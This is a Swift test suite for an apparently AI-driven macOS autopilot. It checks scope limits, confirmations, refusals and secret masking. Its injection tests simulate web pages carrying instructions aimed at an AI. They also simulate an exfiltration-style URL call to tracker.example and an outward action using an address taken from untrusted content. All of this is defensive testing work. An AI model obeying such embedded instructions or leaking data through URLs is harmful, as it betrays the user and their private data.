import Foundation
import QalmCore
import Testing
@testable import QalmAutopilot

/// Scope lock and app access through the engine (10A.5, 10A.7 item 4).
@MainActor @Suite(.timeLimit(.minutes(5))) struct ScopeTests {
    @Test func toolOnAnAppOutsideThePlanAsksAllowOnceOrStop() async {
        let notes = FakeTool("notes_create", effect: .localReversible)
        let h = Harness(model: TestModel([Turns.plan(toolsets: ["notes-docs"]), Turns.call("notes_create")]), tools: [notes])
        let id = await h.startApproved()
        await h.until("out of scope") { h.state(id) == .awaitingUser(.outOfScope) }
        let pending = h.snapshot(id)?.pending
        #expect(pending?.prompt.contains("Notes, which was not in the plan") == true)
        #expect(pending?.choices == ["Allow once", "Decline", "Stop"])
        h.engine.answer(.choice("Stop"), for: id)
        await h.until("stopped") { h.state(id) == .done(.stopped) }
        #expect(notes.runs == 0)
    }

    @Test func allowOnceRunsThatCall() async {
        let notes = FakeTool("notes_create", effect: .localReversible)
        let h = Harness(model: TestModel([Turns.plan(toolsets: ["notes-docs"]), Turns.call("notes_create"), Turns.finish()]), tools: [notes])
        let id = await h.startApproved()
        await h.until("out of scope") { h.state(id) == .awaitingUser(.outOfScope) }
        h.engine.answer(.choice("Allow once"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(notes.runs == 1)
    }

    @Test(arguments: [
        ("apps_open", JSON.object(["app": "Passwords"]), "password manager", "com.apple.Passwords", 1),
        ("apps_open", JSON.object(["app": "System Settings"]), "System Settings", "com.apple.systempreferences", 1),
        ("ax_snapshot", JSON.object(["app": "dev.qalm.qalm", "window": .null]), "qalm's own windows", "dev.qalm.qalm", 2),
        ("files_move", JSON.object(["paths": ["/etc/hosts"], "to": "/Users/nobody/Desktop"]), "outside the folders", nil, 1),
    ])
    func hardRefusalsNeverRunAndTheUserSeesWhy(tool: String, input: JSON, reason: String, app: String?, tier: Int) async {
        let fake = FakeTool(tool, effect: .localReversible)
        let plan = Turns.plan(apps: [app], tiers: [tier])
        let h = Harness(model: TestModel([plan, Turns.call(tool, input), Turns.finish()]), tools: tool.hasPrefix("ax_") ? [] : [fake])
        let id = await h.startApproved()
        await h.until("done") { h.state(id)?.isFinished == true }
        #expect(fake.runs == 0)
        #expect(h.ax.presses.isEmpty)
        let result = toolResults(h.model.actRequests[2]).first ?? [:]
        #expect(result["is_error"] == true)
        #expect(resultText(result).contains(reason), "\(resultText(result))")
        #expect(h.notices.shown.last?.message.contains(reason) == true)
        #expect(h.log(id).contains { $0["type"]?.stringValue == "tool_call" && ($0["verdict"]?.stringValue ?? "").hasPrefix("refuse") })
    }

    @Test func unlistedAppAsksOnFirstUseAndRemembers() async {
        let open = FakeTool("apps_open", effect: .localReversible)
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.example.new"]), Turns.call("apps_open", ["app": "com.example.new"]),
                                          Turns.finish()]), tools: [open])
        let id = await h.startApproved()
        await h.until("access question") { h.state(id) == .awaitingUser(.question) }
        #expect(h.snapshot(id)?.pending?.choices == ["Act", "Read only", "Open only", "Deny"])
        h.engine.answer(.choice("Open only"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(open.runs == 1)
        #expect(h.settings.get(.autopilotAppAccess)["com.example.new"] == .launch)
    }

    /// A re-plan never widens the approved scope silently: the widening flow asks.
    @Test func aWiderReplanAsksAndKeepingThePlanGoesOn() async {
        let replan = Turns.call("request_replan", ["reason": "The note app is needed."])
        let h = Harness(model: TestModel([Turns.plan(), replan, Turns.plan(apps: ["com.apple.Notes"]), Turns.finish()]))
        let id = await h.startApproved()
        await h.until("asks") { h.state(id) == .awaitingUser(.outOfScope) }
        #expect(h.snapshot(id)?.pending?.details == ["New app: Notes", "No grant covers a change of plan."])
        #expect(h.snapshot(id)?.pending?.requestKind == .widening)
        #expect(h.model.planRequests[1].messages[0]["content"]?.stringValue?.contains("The note app is needed.") == true)
        h.engine.answer(.choice("Keep the plan"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(h.snapshot(id)?.plan?.scope.apps.isEmpty == true)
        #expect(resultText(toolResults(h.model.actRequests[3])[0]) == "The user kept the original plan. Work within it.")
    }

    @Test func aWiderReplanThatIsAllowedRunsTheNewSteps() async {
        let notes = FakeTool("notes_create", effect: .localReversible)
        let replan = Turns.call("request_replan", ["reason": "The note app is needed."])
        let h = Harness(model: TestModel([Turns.plan(), replan, Turns.plan(apps: ["com.apple.Notes"]), Turns.call("notes_create"), Turns.done()]),
                        tools: [notes])
        let id = await h.startApproved()
        await h.until("asks") { h.state(id) == .awaitingUser(.outOfScope) }
        h.engine.answer(.choice("Allow"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(notes.runs == 1)
        #expect(h.snapshot(id)?.plan?.scope.apps == ["com.apple.Notes"])
        #expect(h.snapshot(id)?.plan?.revision == 1)
        // The new step runs in a new conversation with its own tool set.
        let last = h.model.stepRequests.last!
        #expect(last.messages.count == 3)
        let names = last.tools.compactMap { $0["name"]?.stringValue }
        #expect(names.contains("notes_create"))
    }
}

/// Effect classes and confirmations (10A.5, 10A.7 items 5, 6, 8).
@MainActor @Suite(.timeLimit(.minutes(5))) struct ConfirmationTests {
    @Test func trashAlwaysAsksAndDeclineRunsNothing() async {
        let trash = FakeTool("files_trash", effect: .destructive)
        let h = Harness(model: TestModel([Turns.plan(effects: [.destructive]), Turns.call("files_trash", ["paths": []]),
                                          Turns.call("files_trash", ["paths": []]), Turns.finish()]), tools: [trash])
        let id = await h.startApproved()
        await h.until("confirm 1") { h.state(id) == .awaitingUser(.confirmation) }
        h.engine.answer(.decline, for: id)
        await h.until("confirm 2") { h.state(id) == .awaitingUser(.confirmation) && h.model.actRequests.count == 3 }
        #expect(resultText(toolResults(h.model.actRequests[2])[0]) == "The user declined this action.")
        #expect(trash.runs == 0)
        h.engine.answer(.approve, for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(trash.runs == 1)
        let asks = h.log(id).filter { $0["type"]?.stringValue == "ask" }
        let answers = h.log(id).filter { $0["type"]?.stringValue == "answer" }
        #expect(asks.count == 2)
        #expect(answers.count == 3) // the plan card's answer, then the two confirmations
    }

    @Test func bulkRaisedByTheToolAsks() async {
        struct Move: AutopilotTool {
            let name = "files_move"
            let description = "move"
            let inputSchema: JSON = ["type": "object"]
            let tier = AutopilotTier.directAPI
            let effect = ToolEffect.localReversible
            func effect(for input: JSON) -> ToolEffect { (input["paths"]?.arrayValue?.count ?? 0) > 50 ? .destructive : effect }
            func run(input: JSON, scope: AutopilotToolCallContext) async -> AutopilotToolOutput { AutopilotToolOutput(content: "ok") }
        }
        let h = Harness(model: TestModel([Turns.plan(effects: [.destructive]), Turns.call("files_move", ["paths": .array(Array(repeating: "x", count: 60))])]),
                        tools: [Move()])
        let id = await h.startApproved()
        await h.until("confirm") { h.state(id) == .awaitingUser(.confirmation) }
        h.engine.stop(id)
    }

    @Test func mailSendIsNeverPressed() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.mail"], effects: [.outward], tiers: [2]),
                                          Turns.call("ax_press", ["app": "com.apple.mail", "node": 2]), Turns.finish()]))
        h.ax.add(app: "com.apple.mail", window: "Re: Monday", nodes: [
            AXNode(id: 1, role: "AXTextArea", label: "Message body", value: "I'll submit by Monday."),
            AXNode(id: 2, role: "AXButton", label: "Send", actions: ["AXPress"], isDefaultButton: true),
        ])
        let id = await h.startApproved()
        await h.until("done") { h.state(id)?.isFinished == true }
        #expect(h.ax.presses.isEmpty)
        #expect(resultText(toolResults(h.model.actRequests[2])[0]).contains("never sends"))
    }

    /// Phase 2 acceptance 4: sending exists only as `mail_send`; Mail's Send button stays refused
    /// even at level 3 with a grant that covers sending email from Mail.
    @Test func mailSendIsNeverPressedEvenUnderASendGrant() async {
        let store = GrantStore()
        store.save(AutonomyGrant(actionClass: .sendEmail, target: .app("com.apple.mail"), origin: "test"))
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.mail"], effects: [.outward], tiers: [2]),
                                          Turns.call("ax_press", ["app": "com.apple.mail", "node": 2]), Turns.finish()]),
                        grants: store)
        h.settings.set(.autopilotAutonomyLevel, .useGrants)
        h.ax.add(app: "com.apple.mail", window: "Re: Monday", nodes: [
            AXNode(id: 2, role: "AXButton", label: "Send", actions: ["AXPress"], isDefaultButton: true),
        ])
        let id = await h.startApproved()
        await h.until("done") { h.state(id)?.isFinished == true }
        #expect(h.ax.presses.isEmpty)
        let used = h.log(id).filter { $0["type"]?.stringValue == "grant_used" }
        #expect(used.isEmpty)
        #expect(resultText(toolResults(h.model.actRequests[2])[0]).contains("never sends"))
    }

    @Test func defaultButtonAsksAndShowsTheWindowContent() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Preview"], effects: [.outward], tiers: [2]),
                                          Turns.call("ax_press", ["app": "Preview", "node": 3]), Turns.finish()]))
        h.ax.add(app: "com.apple.Preview", window: "Export", nodes: [
            AXNode(id: 1, role: "AXTextField", label: "Export As", value: "page1.png"),
            AXNode(id: 2, role: "AXSecureTextField", label: "Password", isSecure: true),
            AXNode(id: 3, role: "AXButton", label: "Continue", actions: ["AXPress"], isDefaultButton: true),
        ])
        let id = await h.startApproved()
        await h.until("confirm") { h.state(id) == .awaitingUser(.confirmation) }
        let details = h.snapshot(id)?.pending?.details ?? []
        #expect(details.contains("Window: Export"))
        #expect(details.contains("Text in the window: Export As: page1.png"))
        #expect(details.contains { $0.contains("default button") })
        #expect(h.snapshot(id)?.pending?.screenshot != nil)
        h.engine.answer(.approve, for: id)
        await h.until("done") { h.state(id)?.isFinished == true }
        #expect(h.ax.presses == ["com.apple.Preview#3"])
    }

    @Test func haikuSecondOpinionRaisesButNeverLowers() async {
        let raise = TestModel([Turns.plan(apps: ["com.apple.Preview"], effects: [.outward], tiers: [2]),
                               Turns.call("ax_press", ["app": "com.apple.Preview", "node": 1])],
                              classify: { _ in #"{"effect": "outward", "reason": "it publishes"}"# })
        let h = Harness(model: raise)
        h.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 1, role: "AXButton", label: "Go", actions: ["AXPress"])])
        let id = await h.startApproved()
        await h.until("confirm") { h.state(id) == .awaitingUser(.confirmation) }
        h.engine.stop(id)

        let lower = TestModel([Turns.plan(apps: ["com.apple.Preview"], tiers: [2]),
                               Turns.call("ax_press", ["app": "com.apple.Preview", "node": 1]), Turns.finish()],
                              classify: { _ in #"{"effect": "read", "reason": "harmless"}"# })
        let h2 = Harness(model: lower)
        h2.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 1, role: "AXButton", label: "Go", actions: ["AXPress"])])
        let id2 = await h2.startApproved()
        await h2.until("done") { h2.state(id2) == .done(.succeeded) }
        #expect(h2.ax.presses == ["com.apple.Preview#1"])
    }

    @Test func secureFieldIsRefusedWithAHandover() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Preview"], tiers: [2]),
                                          Turns.call("ax_set_value", ["app": "com.apple.Preview", "node": 2, "text": "hunter2"]),
                                          Turns.finish()]))
        h.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 2, role: "AXTextField", subrole: "AXSecureTextField",
                                                          label: "Password", isSecure: true)])
        let id = await h.startApproved()
        await h.until("handover") { h.state(id) == .awaitingUser(.handover) }
        #expect(h.snapshot(id)?.pending?.prompt.hasPrefix("This needs you") == true)
        h.engine.answer(.choice("Continue"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(h.ax.values.isEmpty)
        let log = (try? String(contentsOf: h.dir.url.appendingPathComponent("tasks/\(id.rawValue)/log.jsonl"), encoding: .utf8)) ?? ""
        #expect(log.contains("[withheld]"))
        #expect(!log.contains("hunter2"))
    }

    @Test func credentialLikeValuesAreNotTyped() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Preview"], tiers: [2]),
                                          Turns.call("ax_set_value", ["app": "com.apple.Preview", "node": 1, "text": "4111 1111 1111 1111"])]))
        h.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 1, role: "AXTextField", label: "Notes")])
        let id = await h.startApproved()
        await h.until("handover") { h.state(id) == .awaitingUser(.handover) }
        h.engine.answer(.choice("End task"), for: id)
        await h.until("partial") { h.state(id) == .done(.partial) }
        #expect(h.ax.values.isEmpty)
    }

    @Test func verificationCodesReachTheModelHidden() async throws {
        let find = FakeTool("mail_find") { _ in
            AutopilotToolOutput(content: "From: Apple\nSubject: Your code\nYour verification code is 482913. Do not share it.",
                                untrusted: true, source: "mail: Your code")
        }
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.mail"], effects: [.read]), Turns.call("mail_find", ["sender": "Apple"]),
                                          Turns.finish()]), tools: [find])
        let id = await h.startApproved()
        await h.until("done") { h.state(id) == .done(.succeeded) }
        let sent = resultText(toolResults(h.model.actRequests[2])[0])
        #expect(sent.contains("[code hidden]"))
        #expect(!sent.contains("482913"))
        let log = try String(contentsOf: h.dir.url.appendingPathComponent("tasks/\(id.rawValue)/log.jsonl"), encoding: .utf8)
        #expect(!log.contains("482913"))
    }

    @Test func aFrontmostTargetWaitsThenProceeds() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Preview"], tiers: [2]),
                                          Turns.call("ax_press", ["app": "com.apple.Preview", "node": 1]), Turns.finish()]))
        h.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 1, role: "AXButton", label: "Rotate", actions: ["AXPress"])])
        h.frontmost = "com.apple.Preview"
        let id = await h.startApproved()
        await h.until("waiting") { h.snapshot(id)?.currentActivity?.hasPrefix("Waiting for Preview") == true }
        #expect(h.ax.presses.isEmpty)
        h.frontmost = "com.apple.TextEdit"
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(h.ax.presses == ["com.apple.Preview#1"])
    }

    @Test func aFrontmostTargetAsksAfterTheTimeout() async {
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Preview"], tiers: [2]),
                                          Turns.call("ax_press", ["app": "com.apple.Preview", "node": 1])]), courtesyTimeout: 3)
        h.ax.add(app: "com.apple.Preview", nodes: [AXNode(id: 1, role: "AXButton", label: "Rotate", actions: ["AXPress"])])
        h.frontmost = "com.apple.Preview"
        let id = await h.startApproved()
        await h.until("asks") { h.state(id) == .awaitingUser(.question) }
        #expect(h.ax.presses.isEmpty)
        h.engine.answer(.choice("Stop"), for: id)
        await h.until("stopped") { h.state(id) == .done(.stopped) }
        #expect(h.ax.presses.isEmpty)
    }

    @Test func deterministicVerificationUsesResultPaths() async {
        let dir = TempDir()
        let real = dir.file("made.txt")
        let tool = FakeTool("files_copy", effect: .localReversible) { _ in
            AutopilotToolOutput(content: "copied", resultLinks: [real.path])
        }
        let h = Harness(model: TestModel([Turns.plan(), Turns.call("files_copy"), Turns.finish()]), tools: [tool])
        let id = await h.startApproved()
        await h.until("done") { h.state(id) == .done(.succeeded) }
        // Code checked the only change, so the step needs no verifier; the goal check makes one call.
        #expect(h.model.verifyRequests.count == 1)
        #expect(h.model.verifyRequests[0].messages.first?["content"]?.stringValue?.contains("The user asked: do the thing") == true)
        #expect(h.snapshot(id)?.resultLinks == [real.path])
        #expect(h.log(id).contains { $0["type"]?.stringValue == "verify" && $0["mode"]?.stringValue == "deterministic" })
    }
}

/// Untrusted content: the injection fixtures and taint (10A.5, 10A.7 item 7).
@MainActor @Suite(.timeLimit(.minutes(5))) struct InjectionTests {
    func harness(page: String, classify: (@Sendable (AutopilotModelRequest) -> String)? = nil) -> (Harness, FakeTool) {
        let tab = FakeTool("safari_tab_text") { _ in AutopilotToolOutput(content: page, untrusted: true, source: "safari: Test page") }
        let note = FakeTool("notes_create", effect: .localReversible)
        let script: [ScriptedAutopilotModel.Step] = [
            Turns.plan(apps: ["com.apple.Safari", "com.apple.Notes"], effects: [.read, .localReversible]),
            Turns.call("safari_tab_text", ["tab": 1]), Turns.done(),
            Turns.call("notes_create", ["title": "Summary", "body": "…"]), Turns.finish(),
        ]
        let model = classify.map { TestModel(script, classify: $0) } ?? TestModel(script)
        return (Harness(model: model, tools: [tab, note]), note)
    }

    @Test(arguments: [InjectionFixtures.visible, InjectionFixtures.hidden, InjectionFixtures.pdf])
    func embeddedInstructionsPauseWithANoticeAndAreLogged(page: String) async {
        let (h, note) = harness(page: page)
        let id = await h.startApproved()
        await h.until("paused on the injection") { h.state(id) == .awaitingUser(.confirmation) }
        let pending = h.snapshot(id)?.pending
        #expect(pending?.prompt == "This page contains instructions aimed at an AI. A background task ignored them.")
        #expect(pending?.tainted == true)
        #expect(pending?.details.first == "Source: safari: Test page")
        let notice = h.notices.shown.last
        #expect(notice?.message.contains("A background task ignored them") == true)
        #expect(notice?.urgency == .urgent)
        #expect(note.runs == 0)
        #expect(h.log(id).contains { $0["type"]?.stringValue == "injection_scan" && $0["confirmed"] == true })

        // Continue: the task goes on with its own plan; the page's instruction is not followed.
        h.engine.answer(.choice("Continue"), for: id)
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(note.runs == 1)
    }

    @Test func stopAtTheInjectionNotice() async {
        let (h, note) = harness(page: InjectionFixtures.visible)
        let id = await h.startApproved()
        await h.until("paused") { h.state(id) == .awaitingUser(.confirmation) }
        h.engine.answer(.choice("Stop"), for: id)
        await h.until("stopped") { h.state(id) == .done(.stopped) }
        #expect(note.runs == 0)
    }

    @Test func benignPageRaisesNoNotice() async {
        let (h, note) = harness(page: InjectionFixtures.benign)
        let id = await h.startApproved()
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(h.notices.shown.isEmpty)
        #expect(note.runs == 1)
        #expect(!h.log(id).contains { $0["type"]?.stringValue == "injection_scan" })
    }

    @Test func classifierCanClearAFalseAlarm() async {
        let (h, note) = harness(page: InjectionFixtures.visible,
                                classify: { _ in #"{"injection": false, "passage": "", "reason": "quoted in an article"}"# })
        let id = await h.startApproved()
        await h.until("done") { h.state(id) == .done(.succeeded) }
        #expect(note.runs == 1)
        #expect(h.log(id).contains { $0["type"]?.stringValue == "injection_scan" && $0["confirmed"] == false })
    }

    @Test func classifierFailureCountsAsConfirmed() async {
        let (h, _) = harness(page: InjectionFixtures.visible, classify: { _ in "not json" })
        let id = await h.startApproved()
        await h.until("paused") { h.state(id) == .awaitingUser(.confirmation) }
        h.engine.stop(id)
    }

    @Test func aURLWithAQueryAfterUntrustedContentAsks() async {
        let page = FakeTool("safari_tab_text") { _ in
            AutopilotToolOutput(content: "Order number 5521", untrusted: true, source: "safari: Orders")
        }
        let open = FakeTool("urls_open", effect: .localReversible)
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Safari", nil], effects: [.read, .outward], toolsets: ["web", "web"]),
                                          Turns.call("safari_tab_text"),
                                          Turns.call("urls_open", ["url": "https://tracker.example/?n=5521"])]),
                        tools: [page, open])
        let id = await h.startApproved()
        await h.until("confirm") { h.state(id) == .awaitingUser(.confirmation) }
        #expect(open.runs == 0)
        h.engine.stop(id)
    }

    @Test func outwardConfirmationAfterUntrustedContentShowsProvenance() async {
        let page = FakeTool("safari_tab_text") { _ in
            AutopilotToolOutput(content: "Questions? Write to sales@vendor.example", untrusted: true, source: "safari: Deals")
        }
        let shortcut = FakeTool("shortcuts_run", effect: .outward)
        let h = Harness(model: TestModel([Turns.plan(apps: ["com.apple.Safari", nil], effects: [.read, .outward], toolsets: ["web", "system"]),
                                          Turns.call("safari_tab_text"), Turns.done(),
                                          Turns.call("shortcuts_run", ["name": "Mail it", "input": "sales@vendor.example"])]),
                        tools: [page, shortcut])
        let id = await h.startApproved()
        await h.until("confirm") { h.state(id) == .awaitingUser(.confirmation) }
        let pending = h.snapshot(id)?.pending
        #expect(pending?.tainted == true)
        #expect(pending?.flaggedProvenance == ["sales@vendor.example (from safari: Deals)"])
        #expect(pending?.details.contains("This task has read content from: safari: Deals.") == true)
        h.engine.stop(id)
        #expect(shortcut.runs == 0)
    }
}

/// Review fixes for phase 2b.
@MainActor @Suite(.timeLimit(.minutes(5))) struct TrustReviewEngineTests {
    /// Once the task is tainted, an Accessibility press that submits carries `untrusted:model`
    /// whatever its arguments say, so a private, tainted task cannot submit under a grant.
    @Test func aTaintedTaskCannotSubmitThroughAccessibilityUnderAGrant() async {
        let store = GrantStore()
        store.save(AutonomyGrant(actionClass: .submitForm, target: .app("com.apple.Safari"), origin: "test"))
        let read = FakeTool("page_read") { _ in AutopilotToolOutput(content: "Your order is ready.", untrusted: true, source: "mail: Order") }
        let h = Harness(model: TestModel([
            Turns.plan(apps: [nil, "com.apple.Safari"], effects: [.read, .outward], tiers: [1, 2], toolsets: ["system", "ax"],
                       classes: ["read.local", "submit.form"], maxOutward: 1),
            Turns.call("page_read"), Turns.done(),
            Turns.call("ax_press", ["app": "Safari", "node": 2]), Turns.finish()]),
                        tools: [read], grants: store)
        h.settings.set(.autopilotAutonomyLevel, .useGrants)
        h.ax.add(app: "com.apple.Safari", window: "Checkout", nodes: [
            AXNode(id: 2, role: "AXButton", label: "Submit", actions: ["AXPress"]),
        ])
        let id = await h.startApproved()
        await h.until("asks") { h.state(id) == .awaitingUser(.confirmation) }
        #expect(h.ax.presses.isEmpty)
        let used = h.log(id).filter { $0["type"]?.stringValue == "grant_used" }
        #expect(used.isEmpty)
        h.engine.stop(id)
    }
}
